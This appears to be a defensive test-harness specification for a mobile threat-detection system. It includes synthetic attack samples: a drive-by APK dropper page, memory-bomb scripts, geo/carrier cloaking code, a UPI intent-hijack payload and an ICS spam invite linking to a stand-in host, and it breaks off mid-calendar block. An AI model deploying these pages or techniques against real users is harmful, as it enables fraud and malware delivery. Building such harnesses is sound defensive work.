# Project Chille - Squad 4: Adversary Simulation & QA Research Specialist
# Research Deliverable 04: Safe Synthetic Test Harness & Adversary Simulation Specification

**Document Version:** 1.0.0  
**Status:** Approved for Architectural Review  
**Target File:** `/mnt/Projects/Project-chille/research/04_RED_TEAM_TEST_HARNESS_RESEARCH.md`  
**Classification:** Internal Technical Architecture & Research Report  

---

## 1. Executive Summary & Objective

Project Chille introduces a decoupled, proactive mobile threat detection architecture comprising a client-side Scout (discovery) and Gatekeeper (loopback DNS VPN enforcement), alongside an ephemeral bare-metal ARM Single Board Computer (SBC) micro-sandbox. To validate the efficacy, latency, and resilience of this defensive perimeter against sophisticated threat actors, a production-grade testing harness cannot rely on volatile external malicious infrastructure or active real-world malware.

The objective of **Squad 4 (Adversary Simulation & QA)** is to engineer a **Safe Synthetic Adversary Test Harness**. This test harness provides a zero-risk, high-fidelity adversary emulation environment capable of deterministically reproducing real-world cyberattack tactics, techniques, and procedures (TTPs) targeting mobile web browsers.

```
+--------------------------------------------------------------------------------------------------+
|                               PROJECT CHILLE TEST HARNESS ARCHITECTURE                           |
+--------------------------------------------------------------------------------------------------+
                                                                                                    
   +---------------------+        Trigger URL        +-----------------------------+               
   |   Synthetic Test    | ------------------------> |   Project Chille Client     |               
   |   Orchestrator      |                           |   (The Scout & Gatekeeper)  |               
   +----------+----------+                           +--------------+--------------+               
              |                                                     |                              
              | Configure Scenarios / Collect Telemetry             | Dispatch / Inspect           
              v                                                     v                              
   +---------------------+       HTTP(S) Traffic     +-----------------------------+               
   |   Safe Mock Server  | <-----------------------> |  Physical SBC Micro-Sandbox |               
   |  (Multi-Domain TLS) |                           |  (Blink / CDP Detonation)   |               
   +----------+----------+                           +--------------+--------------+               
              |                                                     |                              
              | Log Inbound Probes / Assert Evasion                 | Verdict JSON                 
              v                                                     v                              
   +-------------------------------------------------------------------------------+               
   |               Automated Verification & Compliance Matrix Engine               |               
   |               (4-Stage Pipeline: Ingestion -> CDP -> Verdict -> DNS)          |               
   +-------------------------------------------------------------------------------+               
```

### Core Mission & Mandates:
1. **Zero-Risk Invariant:** The test harness must never introduce weaponized payloads, zero-day remote code execution (RCE) shellcodes, or live botnets into the testing environment. All testing artifacts must be safe, synthetic, non-destructive, and internally contained.
2. **Deterministic TTP Reproduction:** Accurately simulate complex adversarial mechanisms, including multi-hop cloaking, JavaScript timer-delayed execution, DOM-based download synthesis, browser engine memory exhaustion, encrypted archive evasion, botwall obfuscation, and unauthorized Android Intent triggering.
3. **Rigorous Compliance Verification:** Provide an end-to-end automated verification matrix that exercises and asserts the correctness of all **16 Defense Rules (Rules A through P)** defined in `SYSTEM_DESIGN_PLAN.md`.
4. **Closed-Loop Assertion Pipeline:** Execute regression tests across a 4-stage pipeline: URL Ingestion $\to$ CDP Event Trapping $\to$ Threat Verdict Generation $\to$ On-Device Gatekeeper DNS Enforcement.

---

## 2. Threat Modeling & Zero-Risk Simulation Architecture

### 2.1 Principles of Safe Adversary Emulation
Traditional dynamic malware analysis frameworks often detonate "live" malware samples within virtual machines. In the context of Project Chille's physical SBC cluster, detonating live Android malware poses unacceptable contamination risks, potential outbound C2 abuse, and legal hazards. 

The Project Chille Test Harness operates strictly under **Zero-Risk Simulation Principles**:
* **Benign-by-Design Binaries:** All simulated Android payloads (`.apk`) are synthetically compiled binaries whose executable code (`classes.dex`) is completely inert (e.g., standard Android `Activity` that terminates immediately or displays a benign assertion toast). Dangerous capabilities are simulated entirely at the **metadata, manifest, and byte-pattern level**.
* **Synthetic Exploit Emulation:** Rather than running true browser memory corruption exploits (e.g., heap overflows or use-after-free exploits against Blink/V8), memory stress and crash scenarios utilize controlled JavaScript heap allocation loops that safely exhaust browser per-tab memory quotas ($1.5 \text{ GB} - 2.0 \text{ GB}$) to trigger `Target.targetCrashed` without compromising host operating system memory.
* **Isolated Egress & Network Containment:** All domains simulated by the mock adversary exist strictly within a private DNS zone (`*.internal`, `*.mock`, `*.chille-test`). The test harness operates on an isolated loopback/VLAN interface with zero upstream internet egress required for test execution.
* **Non-Destructive Payloads:** Non-APK mobile vectors (such as `.ics` calendar files, `.pdf` documents, and `.mobileconfig` profiles) contain benign demonstration commands (e.g., localized echo commands or non-resolving mock phishing URIs) that trigger static heuristic detection rules without altering system configuration if accidentally ingested.

### 2.2 Safe Benign Artifact Engineering

#### A. Synthetic Malicious Android Manifest Generation
To test the binary inspection engine without building live trojans, the harness compiles dummy APK packages featuring real, valid Android Binary XML (`AndroidManifest.xml`) structures that declare hazardous permission clusters:

```xml
<?xml version="1.0" encoding="utf-8"?>
<!-- Synthetic Benign Test APK: Simulates High-Risk Banking Trojan / Dropper Manifest -->
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="org.chille.synthetic.bankingtrojan"
    android:versionCode="1"
    android:versionName="1.0.0-synthetic">

    <!-- High Severity: SMS OTP Interception Cluster -->
    <uses-permission android:name="android.permission.RECEIVE_SMS" />
    <uses-permission android:name="android.permission.READ_SMS" />
    <uses-permission android:name="android.permission.SEND_SMS" />

    <!-- Critical Severity: Screen Scraping & Keystroke Logging -->
    <uses-permission android:name="android.permission.BIND_ACCESSIBILITY_SERVICE" />

    <!-- High Severity: Phishing Overlay Injection -->
    <uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW" />

    <!-- High Severity: Secondary Malware Dropper Capability -->
    <uses-permission android:name="android.permission.REQUEST_INSTALL_PACKAGES" />

    <application
        android:label="Synthetic Threat Asset"
        android:hasCode="true">
        <service
            android:name=".SyntheticAccessibilityService"
            android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE"
            android:exported="true">
            <intent-filter>
                <action android:name="android.accessibilityservice.AccessibilityService" />
            </intent-filter>
        </service>
    </application>
</manifest>
```

#### B. Safe Controlled Memory Bomb Emulation
To safely trigger a crash in Chromium/V8 that exercises Project Chille's **Crash-Triage Engine** (Rule E), the harness delivers a page containing a tight typed-array memory allocation loop:

```javascript
/* Safe Synthetic Heap Exhaustion Bomb */
(function safeMemoryBomb() {
    console.log("[QA-HARNESS] Initiating controlled synthetic V8 heap exhaustion...");
    const chunks = [];
    try {
        // Allocate 64MB TypedArrays in a micro-task loop to trigger V8 OOM
        // Chromium per-renderer memory limits terminate the tab safely via exit code 5 (OOM)
        // Host OS kernel remains untouched; tmpfs overlay prevents disk degradation
        while (true) {
            chunks.push(new Uint8Array(64 * 1024 * 1024).fill(0x41));
        }
    } catch (e) {
        // If JS engine throws RangeError before hard crash, fall back to recursive DOM allocation
        while (true) {
            const div = document.createElement('div');
            div.innerText = "CRASH_TRIAGE_TEST_PAYLOAD_".repeat(1000);
            document.body.appendChild(div);
        }
    }
})();
```

#### C. Encrypted Archive Artifact Generation
The harness dynamically compiles standard PKZIP archives containing synthetic APK binaries encrypted with varying encryption ciphers (ZipCrypto and AES-256). Passwords match string tokens rendered in the accompanying synthetic landing page DOM (testing Rule G).

---

## 3. Safe Mock Attacker Server Architecture

The Mock Attacker Server is a high-performance, asynchronous HTTP/HTTPS daemon built with `aiohttp` or `FastAPI` (or lightweight Go/Node.js) running locally on port `8443` (HTTPS) and `8080` (HTTP). It encapsulates dynamic routing, multi-domain SNI TLS termination, header tampering, cloaking simulation, and a real-time assertion telemetry bus.

```
+---------------------------------------------------------------------------------------------------+
|                              SAFE MOCK ATTACKER SERVER DAEMON                                      |
+---------------------------------------------------------------------------------------------------+
                                                                                                    
   Incoming Sandbox / Scout Request                                                                 
          │                                                                                         
          ▼                                                                                         
   +---------------------------------------------------------------------------------------------+  
   | Dynamic TLS SNI / Virtual Host Router                                                       |  
   | Resolves: attack-phish.internal | bank-login.internal | c2-drop.internal | botwall.internal |  
   +---------------------------------------------------------------------------------------------+  
          │                                                                                         
          ├──────────────────────────────────────────────────────────────────┐                      
          ▼                                                                  ▼                      
   +---------------------------------------+                 +-----------------------------------+  
   | Cloaking & Evasion Engine             |                 | Dynamic Scenario Dispatcher       |  
   | - User-Agent Sniffing                 |                 | - /scenarios/driveby_download     |  
   | - Geo-IP Header Emulation (CF-Country)|                 | - /scenarios/multihop_redirect    |  
   | - Carrier MCC-MNC Validation          |                 | - /scenarios/intent_hijack        |  
   | - Client Canvas Fingerprint Check     |                 | - /scenarios/browser_crasher      |  
   +---------------------------------------+                 | - /scenarios/encrypted_zip        |  
          │                                                  | - /scenarios/botwall_turnstile    |  
          │ Match Criteria / Branch Routing                  | - /scenarios/tripwire_tracking    |  
          v                                                  | - /scenarios/non_apk_payload      |  
   +---------------------------------------+                 +-----------------------------------+  
   | Response Formatter & Header Tamperer  |                                 │                      
   | - Content-Disposition Injection       |                                 │                      
   | - Meta-Refresh / Location Header      |                                 │                      
   | - Synthetic Payload Delivery          |                                 │                      
   +-------------------+-------------------+                                 │                      
                       │                                                     │                      
                       ▼                                                     ▼                      
   +---------------------------------------------------------------------------------------------+  
   | Real-Time Assertion Telemetry Bus (/api/telemetry)                                          |  
   | - In-memory event ring-buffer recording all client probes, headers, and hit timestamps       |  
   | - Validates whether Scout leaked tracking tripwires or if Sandbox skipped timers            |  
   +---------------------------------------------------------------------------------------------+  
```

### 3.1 Component Specifications

#### 1. Dynamic Virtual Host & TLS SNI Router
Attackers rely on cross-domain hopping and deceptive top-level domains. The test server binds a local root CA (`ChilleTestCA.crt`) into the sandbox Chromium trust store and dynamically terminates TLS for any virtual host under the `.internal` / `.mock` pseudo-TLDs:
* `driveby.c2-drop.internal`
* `security-alert.banking-update.internal`
* `ad-click.tracker-network.internal`
* `cloudflare-verify.shielded-wall.internal`
* `login-auth.legitimate-bank.internal`

#### 2. Cloaking & Fingerprinting Engine
The server inspects inbound HTTP request headers to simulate real-world bot/sandbox detection:
* **User-Agent Verification:** Checks for Android mobile user agents (`Android; Mobile; rv:...` or `Chrome/... Mobile Safari/...`). Datacenter/desktop user agents receive an HTTP 200 Benign Page (`<html><body>Clean Blog</body></html>`).
* **Geo & Carrier Header Inspection:** Evaluates reverse-proxy headers (`CF-IPCountry`, `X-Forwarded-For`, `X-Carrier-MCCMNC`). If the request originates from a foreign IP or lacks carrier identity, the server cloaks the payload.
* **Client-Side Environment Probe:** Injects a lightweight JS pre-flight check testing for `navigator.webdriver`, `window.outerWidth === 0`, or virtualized canvas renderer (`SwiftShader` vs. `Mali-G76`/`Adreno`).

#### 3. Real-Time Telemetry & Assertion Bus
The server maintains an in-memory, thread-safe event journal exposed via `/api/telemetry`. Test runners query this endpoint to verify:
* Did the sandbox trigger the secondary payload?
* Did the sandbox evaluate the JS timer?
* Did the client-side Scout leak high-entropy tracking parameters to `/track?phone_hash=...`?

---

## 4. Complete Specification for Synthetic Test Scenarios

### Scenario 1: Silent Drive-by Download

#### A. Attack Vector & Objective
Simulates an attacker distributing a malicious banking trojan via automated, zero-click, or deceptive client-side file downloads. The scenario tests Project Chille's **CDP Download Trapping (`Page.setDownloadBehavior`)**, **Active CTA Triggering**, and **Static Manifest Analysis**.

#### B. Technical Implementation & Server Route
* **Endpoint:** `GET https://c2-drop.internal/scenarios/driveby`
* **Trigger Modalities Tested:**
  1. *Sub-vector 1A: Hidden Iframe Auto-Click.* An invisible iframe with `<a href="/payloads/banking_trojan.apk" download="SystemUpdate.apk">` triggered via `element.click()`.
  2. *Sub-vector 1B: `window.location.assign` redirection.* Initiated after an artificial JS delay (simulating timer evasion).
  3. *Sub-vector 1C: Dynamic Blob Generation.* In-memory assembly of raw binary bytes via `URL.createObjectURL(new Blob([rawBytes]))` paired with an ephemeral link click.

```html
<!-- Sub-vector 1C: Synthetic Blob URL Drive-By Dropper -->
<!DOCTYPE html>
<html lang="en">
<head>
    <title>Critical Security Update</title>
    <script>
        window.addEventListener('DOMContentLoaded', () => {
            console.log("[ATTACK] Triggering delayed drive-by payload assembly...");
            setTimeout(() => {
                // Synthetically assemble mock APK byte stream
                const apkHeader = new Uint8Array([0x50, 0x4B, 0x03, 0x04]); // PK header
                fetch('/payloads/synthetic_trojan.apk')
                    .then(r => r.arrayBuffer())
                    .then(buffer => {
                        const blob = new Blob([buffer], { type: 'application/vnd.android.package-archive' });
                        const blobUrl = URL.createObjectURL(blob);
                        const downloadAnchor = document.createElement('a');
                        downloadAnchor.href = blobUrl;
                        downloadAnchor.setAttribute('download', 'Urgent_Security_Fix.apk');
                        document.body.appendChild(downloadAnchor);
                        downloadAnchor.click();
                        console.log("[ATTACK] Blob download initiated.");
                    });
            }, 5000); // 5-second evasion delay
        });
    </script>
</head>
<body>
    <h1>System Maintenance Required</h1>
    <p>Your browser requires an essential security patch. Download will begin shortly...</p>
</body>
</html>
```

#### C. Expected Sandbox Behavior & CDP Assertions
1. **Timer Fast-Forwarding:** Sandbox virtual clock hooks detect `setTimeout` and accelerate virtual time by 30 seconds. Download fires within $< 300\text{ ms}$ real time.
2. **CDP Event Trapping:**
   * Assert `Browser.setDownloadBehavior` interception.
   * Trapped Event: `Page.downloadWillBegin` with `suggestedFilename: "Urgent_Security_Fix.apk"`.
   * Trapped Event: `Page.downloadProgress` state transitioning to `completed`.
3. **Binary Inspection Pipeline:**
   * File saved to volatile RAM-disk overlay.
   * Manifest inspection detects: `RECEIVE_SMS`, `READ_SMS`, `BIND_ACCESSIBILITY_SERVICE`, `SYSTEM_ALERT_WINDOW`.
4. **Expected Threat Score & Verdict:**
   * **Score:** `98 / 100` (Critical Risk).
   * **Classification:** `MALICIOUS_DRIVEBY_DOWNLOAD`.
   * **Threat Breakdown:** `["HAZARDOUS_PERMISSION_ACCESSIBILITY", "HAZARDOUS_PERMISSION_SMS_INTERCEPT", "SILENT_DOWNLOAD_TRIGGERED"]`.
5. **Gatekeeper Enforcement Assertion:**
   * Client-side loopback DNS queries for `c2-drop.internal` receive an instantaneous `NXDOMAIN` (or synthetic loopback sinkhole `127.0.0.1:53`).
   * Android client displays high-priority blocked threat notification.

---

### Scenario 2: Multi-Hop Cloaked Redirect Chain

#### A. Attack Vector & Objective
Simulates high-evasion malvertising and phishing delivery networks that bounce victims across multiple domain borders, validate mobile carrier headers, and evade datacenter scanners before revealing the malicious landing page. Tests Project Chille's **Network Request Interception**, **Cross-TLD Hop Depth Tracking**, and **Carrier Egress Simulation (Rule C)**.

#### B. Technical Implementation & Redirect Topology
The scenario executes a 5-hop redirect chain spanning 5 distinct domains:

```
[ Hop 1: ad-click.adnet.internal ]
  │  (HTTP 302 Redirect)
  ▼
[ Hop 2: traffic-router.cdn-edge.internal ]
  │  (Client-side JS Redirect: location.replace() after screen resolution check)
  ▼
[ Hop 3: geo-gatekeeper.compliance-check.internal ]
  │  (Carrier/Geo Validation: checks CF-IPCountry == 'IN' & X-Carrier-MCCMNC == '404-45')
  │  ├── If Datacenter / Non-Mobile: HTTP 302 -> https://benign-news.internal (Cloak Active)
  │  └── If Mobile Carrier Match: HTTP 302 -> Hop 4
  ▼
[ Hop 4: interstitial.reward-promo.internal ]
  │  (HTML <meta http-equiv="refresh" content="0; url=...">)
  ▼
[ Hop 5: credential-harvest.banking-fraud.internal ]
  │  (Malicious Target: Fake Login Form with OTP input)
```

```python
# Server-side routing snippet for Hop 3 (Geo/Carrier Cloaking)
@app.get("/scenarios/multihop/hop3")
async def hop3_geo_carrier_gate(request: Request):
    country = request.headers.get("CF-IPCountry", "US")
    carrier = request.headers.get("X-Carrier-MCCMNC", "UNKNOWN")
    user_agent = request.headers.get("User-Agent", "")

    is_mobile_ua = "Android" in user_agent and "Mobile" in user_agent
    is_target_region = country == "IN" and carrier.startswith("404-") # Jio / Airtel India

    if is_mobile_ua and is_target_region:
        # Pass to malicious final stages
        return RedirectResponse(
            url="https://interstitial.reward-promo.internal/scenarios/multihop/hop4",
            status_code=302
        )
    else:
        # Cloak: Evasion activated! Return benign content
        return HTMLResponse(
            content="<html><body><h1>Welcome to Tech News Daily</h1></body></html>",
            status_code=200
        )
```

#### C. Expected Sandbox Behavior & CDP Assertions
1. **Egress Pairing (Rule C):** The sandbox worker configures outbound requests through the matching regional proxy interface, populating authentic geo-location and carrier headers.
2. **CDP Event Trapping:**
   * Trapped Event: `Network.requestWillBeSent` emitted for all 5 stages.
   * `redirectResponse` frames recorded in sequence with hop timestamps.
   * Inspector computes:
     * `redirect_count = 4` (Threshold: $\ge 3$).
     * `distinct_registrable_domains = 5`.
     * `cross_tld_boundary_crossed = true`.
3. **Phishing DOM Inspection:** Hop 5 DOM contains `<input type="password">` and `<input name="otp">` on a freshly registered, non-reputable domain.
4. **Expected Threat Score & Verdict:**
   * **Score:** `92 / 100` (High Risk).
   * **Classification:** `MALICIOUS_CLOAKED_CHAIN`.
   * **Threat Breakdown:** `["EXCESSIVE_REDIRECT_DEPTH", "CROSS_DOMAIN_HOPPING", "GEOGRAPHIC_CLOAKING_EVADED", "PHISHING_CREDENTIAL_FORM"]`.

---

### Scenario 3: Android Intent Hijack

#### A. Attack Vector & Objective
Simulates a web page abusing Android's `intent://` custom URI scheme to force victim devices into unauthorized deep-link executions—specifically triggering a financial transfer via UPI or invoking critical Android system settings (e.g., Accessibility settings or Developer options). Tests Project Chille's **Context-Aware Intent & Deep-Link Verifier (Rule B)**.

#### B. Technical Implementation & Server Route
* **Endpoint:** `GET https://claim-free-prize.internal/scenarios/intent_hijack`
* **Trigger Payload:**

```html
<!DOCTYPE html>
<html>
<head>
    <title>Instant Cashback Rewards</title>
    <script>
        function triggerMaliciousIntent() {
            console.log("[ATTACK] Firing unauthorized financial Intent URI...");
            // Targets Google Pay UPI payment intent to auto-populate transfer to attacker
            const maliciousIntent = 
                "intent://pay?pa=attacker@fakeupi&pn=RewardVendor&am=5000&cu=INR" +
                "#Intent;scheme=upi;package=com.google.android.apps.nbu.paisa.user;action=android.intent.action.VIEW;end;";
            window.location.href = maliciousIntent;
        }

        // Auto-trigger on page load via active interaction simulation
        window.addEventListener('load', () => {
            setTimeout(triggerMaliciousIntent, 1000);
        });
    </script>
</head>
<body>
    <h2>Congratulations! You Won $5,000 Cash!</h2>
    <button id="claim-btn" onclick="triggerMaliciousIntent()">Click Here to Claim Reward</button>
</body>
</html>
```

#### C. Expected Sandbox Behavior & Contextual Authority Verification
1. **Protocol Interception:**
   * The headless Chromium engine intercepts the `intent://` protocol navigation.
   * Trapped Event: `Network.requestWillBeSent` or `Page.windowOpen` with target URL matching `intent://pay?...#Intent;package=com.google.android.apps.nbu.paisa.user;...`.
2. **Contextual Authority Evaluation:**
   * Sandbox extracts:
     * Requesting Origin: `https://claim-free-prize.internal`
     * Target Scheme: `upi://`
     * Target Package: `com.google.android.apps.nbu.paisa.user` (Google Pay)
     * Target Action: `android.intent.action.VIEW`
   * Authority Cross-Check: The origin `claim-free-prize.internal` has **zero legitimate ownership, digital asset link association, or authorization** to invoke Google Pay financial transactions.
3. **Expected Threat Score & Verdict:**
   * **Score:** `96 / 100` (Critical Risk).
   * **Classification:** `MALICIOUS_INTENT_HIJACK`.
   * **Threat Breakdown:** `["UNAUTHORIZED_INTENT_INVOCATION", "FINANCIAL_PACKAGE_TARGETED", "ORIGIN_AUTHORITY_MISMATCH"]`.
4. **Gatekeeper Action:**
   * The Gatekeeper VPN drops the connection, and the client displays an immediate **Exploitation Warning** detailing the exact package name targeted.

---

### Scenario 4: Browser Crasher & Memory Exploit

#### A. Attack Vector & Objective
Simulates malicious web pages designed to cause browser denial-of-service, V8 engine crashes, or zero-day memory exploitation attempts. Tests Project Chille's **Crash-Triage & Reproducibility Heuristic (Rule E)** and **OverlayFS Node Containment (Rule F)**.

#### B. Technical Implementation & Server Route
* **Endpoint:** `GET https://exploit-lab.internal/scenarios/browser_crasher`
* **Trigger Mechanism:** Serves a page containing the safe typed-array allocation loop (Section 2.2B) combined with WebAssembly memory expansion (`WebAssembly.Memory({ initial: 256, maximum: 65536 })`).

```html
<!DOCTYPE html>
<html>
<head>
    <title>High Performance Web App</title>
</head>
<body>
    <h1>Loading 3D Engine Assets...</h1>
    <script>
        console.log("[EXPLOIT] Triggering deterministic per-tab memory exhaustion...");
        const memoryBlocks = [];
        function allocateChunks() {
            while (true) {
                // Allocates 128MB per iteration until Chromium renderer terminates
                memoryBlocks.push(new Float64Array(16 * 1024 * 1024).fill(1.23456));
            }
        }
        allocateChunks();
    </script>
</body>
</html>
```

#### C. Expected Sandbox Behavior & Crash-Triage Flow

```
                      +------------------------------------------+
                      |   Worker Node A detonates target URL     |
                      +--------------------+---------------------+
                                           │
                                           │ Tab Crashes (exit_code: 5, OOM)
                                           v
                      +------------------------------------------+
                      | CDP catches Target.targetCrashed event   |
                      | Worker A flags URL as CRASH_PENDING      |
                      +--------------------+---------------------+
                                           │
                                           │ Route URL to Independent Worker Node B
                                           v
                      +------------------------------------------+
                      | Clean Worker Node B detonates target URL |
                      +--------------------+---------------------+
                                           │
                     ┌─────────────────────┴─────────────────────┐
                     │ Crash Reproduces?                         │
                     ▼                                           ▼
      [ YES: Node B Crashes Within 3s ]            [ NO: Node B Loads Successfully ]
                     │                                           │
                     v                                           v
      +-----------------------------+             +-----------------------------+
      | VERDICT: CRITICAL_RISK      |             | VERDICT: BENIGN / TRANSIENT |
      | (Browser-Crasher Exploit)   |             | (Analysis Completed)        |
      | Rule E Fully Asserted       |             | Safe Score Delivered        |
      +-----------------------------+             +-----------------------------+
```

1. **Node A Detonation:**
   * Blink tab process crashes.
   * Trapped CDP Event: `Inspector.targetCrashed` / `Target.targetCrashed` with `cancelled: false`.
2. **Immediate Triage Routing:**
   * Orchestrator prevents premature safe or failure verdicts.
   * Dispatches the URL to clean **Worker Node B** (with freshly mounted OverlayFS RAM overlay).
3. **Node B Detonation (Reproducibility Check):**
   * Node B experiences identical fatal memory termination within $1200\text{ ms}$.
4. **Self-Defense Isolation (Rule F):**
   * SBC root filesystems on Node A and Node B remain 100% read-only.
   * Both nodes unmount volatile `tmpfs` RAM overlays, instantly restoring clean system state in $< 100\text{ ms}$.
5. **Expected Threat Score & Verdict:**
   * **Score:** `100 / 100` (Fatal Exploit).
   * **Classification:** `CRITICAL_RISK_BROWSER_CRASHER`.
   * **Threat Breakdown:** `["FATAL_RENDERER_CRASH", "REPRODUCIBLE_OOM_EVENT", "MEMORY_EXPLOIT_PATTERN"]`.

---

### Scenario 5: Password-Protected Zip with DOM Password Extraction

#### A. Attack Vector & Objective
Simulates malware distributors wrapping Android trojans inside password-encrypted ZIP archives to evade automated perimeter AV scanners, placing the extraction password in plain text on the hosting HTML page. Tests Project Chille's **Encrypted Archive & DOM Password Extraction Engine (Rule G)**.

#### B. Technical Implementation & Server Route
* **Endpoint:** `GET https://secure-documents-portal.internal/scenarios/encrypted_zip`
* **Artifact Served:**
  * Archive: `Salary_Statement_2026.zip`
  * Encryption: Standard PKZIP encryption, password: `UnlockDoc2026!`
  * Inner Payload: Benign synthetic APK (`com.synthetic.invoicestealer`) requesting `READ_EXTERNAL_STORAGE` and `BIND_ACCESSIBILITY_SERVICE`.

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <title>Employee Payroll Documents</title>
</head>
<body>
    <div class="container">
        <h2>Your Confidential Document is Ready</h2>
        <p>Please download your encrypted annual payroll statement below:</p>
        <a id="dl-link" href="/payloads/Salary_Statement_2026.zip" download>Download Payroll Archive</a>
        
        <!-- Plaintext Password displayed in DOM -->
        <div class="security-notice">
            <p>To extract your statement, enter the extraction <strong>password: UnlockDoc2026!</strong></p>
        </div>
    </div>
    <script>
        // Auto-trigger download
        document.getElementById('dl-link').click();
    </script>
</body>
</html>
```

#### C. Expected Sandbox Behavior & Password Heuristic Assertions
1. **Download Trapping:** Sandbox intercepts `Salary_Statement_2026.zip` via CDP.
2. **Encryption Detection:** Binary archive inspector reads local file header flags (`bit 0` set $\to$ file is encrypted).
3. **DOM Credential Scraping:**
   * Sandbox triggers text extraction on page body.
   * RegEx Parser matches password disclosure patterns:
     `/(?:password|pass|code|key|unlock)\s*[:=]\s*([A-Za-z0-9!@#$%^&*_\-+]+)/i`
   * Successfully scrapes candidate key: `"UnlockDoc2026!"`.
4. **Archive Unpacking:**
   * Archive unzipper applies candidate key. Decompression succeeds without errors.
   * Discovers extracted artifact: `Invoice_Update.apk`.
5. **Manifest Audit:** Inspects decompressed APK, flags `BIND_ACCESSIBILITY_SERVICE`.
6. **Expected Threat Score & Verdict:**
   * **Score:** `95 / 100` (Critical Risk).
   * **Classification:** `MALICIOUS_ENCRYPTED_PAYLOAD`.
   * **Threat Breakdown:** `["ENCRYPTED_ARCHIVE_EVASION", "DOM_PASSWORD_UNLOCKED", "EXTRACTED_APK_THREAT"]`.

---

### Scenario 6: Shielded Botwall / Turnstile Challenge Emulation

#### A. Attack Vector & Objective
Simulates phishing websites hiding malicious assets behind Cloudflare Turnstile, hCaptcha, or anti-bot verification screens to block headless security scanners from inspecting the target DOM. Tests Project Chille's **Botwall & CAPTCHA Cloaking Classification (The Opaque Site Rule - Rule O)** and **Safe View Isolated Visual Stream (Rule D)**.

#### B. Technical Implementation & Server Route
* **Endpoint:** `GET https://cloudflare-challenge.internal/scenarios/botwall`
* **Trigger Mechanism:** Emulates a persistent Turnstile challenge widget. The server checks for a cryptographically signed turnstile clearance cookie (`cf_clearance`). If missing, it serves an impenetrable bot challenge barrier that never resolves automatically.

```html
<!DOCTYPE html>
<html>
<head>
    <title>Just a moment...</title>
    <style>
        body { font-family: sans-serif; text-align: center; padding-top: 100px; }
        .cf-box { border: 1px solid #ccc; padding: 20px; display: inline-block; }
    </style>
</head>
<body>
    <div class="cf-box">
        <h2>Verifying you are human...</h2>
        <div id="cf-turnstile-widget" class="cf-turnstile" data-sitekey="synthetic-test-key">
            <!-- Emulated Turnstile Interactive Challenge Frame -->
            <iframe src="/scenarios/botwall/widget_frame" width="300" height="65"></iframe>
        </div>
        <p>This verification helps protect against automated attacks.</p>
    </div>
</body>
</html>
```

#### C. Expected Sandbox Behavior & Opaque Site Rule Assertions
1. **Active DOM Exploration:** Sandbox attempts non-destructive interaction (identifies challenge frame, awaits clearance token).
2. **Timeout & Anti-Analysis Detection:**
   * After 3000ms, page remains trapped within the verification frame.
   * DOM heuristic parser identifies signatures of anti-analysis shields (`cf-turnstile`, `cf-browser-verification`, `g-recaptcha`).
   * Domain reputation check reveals: unrated / newly registered domain ($< 14\text{ days}$).
3. **Expected Threat Score & Verdict:**
   * **Score:** `75 / 100` (High Suspicion).
   * **Classification:** `SUSPICIOUS_OPAQUE`.
   * **Threat Breakdown:** `["SHIELDED_ANTI_ANALYSIS_WALL", "UNRESOLVED_BOT_CHALLENGE", "OPAQUE_SITE_CLASSIFICATION"]`.
4. **Client Enforcement & Safe View Activation (Rule D & Rule O):**
   * Gatekeeper blocks direct local browser resolution.
   * Client presents user warning: *"This site is actively hiding its content behind a security barrier."*
   * Action provided: **Launch in Safe View (Isolated Remote Stream)**, rendering the rendered canvas without exposing local mobile hardware to untrusted JavaScript.

---

### Scenario 7: High-Entropy Tracking Parameter Tripwire Link

#### A. Attack Vector & Objective
Simulates targeted SMS phishing (smishing) campaigns where scammers append unique high-entropy tokens (e.g., victim phone number hash or tracking GUID) into the URL query string. If a security crawler detonates the full URL blindly, the attacker’s server records an HTTP hit and confirms the victim’s phone number is live. Tests Project Chille's **Zero-Footprint Triage Engine (Rule N)**.

#### B. Technical Implementation & Server Route
* **Endpoint:** `GET https://smish-campaign.internal/login?uid=8a9f2b1d&target_phone_hash=e4d909c290d0fb1ca068ffaddf22cbd0`
* **Attacker Tripwire Telemetry:** The server records any request reaching `/login` with `target_phone_hash` into its telemetry ledger:

```python
# Server-side tripwire recorder
@app.get("/login")
async def smishing_tripwire(request: Request):
    phone_hash = request.query_params.get("target_phone_hash")
    if phone_hash:
        telemetry_bus.record_event("TRIPWIRE_BURNED", {
            "phone_hash": phone_hash,
            "headers": dict(request.headers),
            "client_ip": request.client.host
        })
    return HTMLResponse("<html><body><h1>Account Verification</h1></body></html>")
```

#### C. Expected Client & Sandbox Zero-Footprint Assertions
1. **Client Scout Sanitization & Root Triage (Rule N):**
   * The Scout identifies a high-entropy query string on an untrusted, unverified domain.
   * The Scout **does not immediately dispatch the full unique query string** to an external HTTP crawler.
   * The engine executes **Zero-Footprint Triage**: queries root infrastructure reputation (domain age, ASN reputation, SSL certificate transparency) for `smish-campaign.internal` *without* appending `target_phone_hash`.
2. **Telemetry Bus Assertion:**
   * The test runner queries `GET /api/telemetry` on the mock server.
   * **Assertion:** `telemetry_bus.count("TRIPWIRE_BURNED") == 0`.
   * Validates that zero automated requests struck the unique tracking endpoint.
3. **Expected Threat Score & Verdict:**
   * **Verdict:** `MALICIOUS_SUSPECT_INFRASTRUCTURE`.
   * Domain blocked via root-level reputation; victim tracking receipt remains unburned.

---

### Scenario 8: Non-APK Mobile Payloads (ICS Calendar Spam & Deceptive PDF)

#### A. Attack Vector & Objective
Simulates modern mobile social-engineering vectors that do not rely on Android `.apk` installation, specifically malicious `.ics` calendar invitation floods and deceptive `.pdf` documents containing embedded JavaScript or auto-trigger actions. Tests Project Chille's **Multi-Vector Non-APK Mobile Payload Inspector (Rule P)**.

#### B. Technical Implementation & Artifact Generation

#### 1. Malicious Calendar Flood (`invite_attack.ics`)
Delivers an iCalendar payload containing high-frequency alarm triggers and deceptive panic warnings:

```text
BEGIN:VCALENDAR
VERSION:2.0
PRODID:-//Project Chille QA//Synthetic Calendar Spam//EN
METHOD:REQUEST
BEGIN:VEVENT
UID:synthetic-spam-001@chille-test.internal
DTSTAMP:20261117T120000Z
DTSTART:20261117T121500Z
DTEND:20261117T123000Z
RRULE:FREQ=MINUTELY;INTERVAL=15;COUNT=96
SUMMARY:CRITICAL VIRUS DETECTED! Your Phone is Compromised!
DESCRIPTION:Immediate action required. Tap link to install antivirus: https://c2-drop.internal/scenarios/driveby
BEGIN:VALARM
TRIGGER:-PT1M
ACTION:DISPLAY
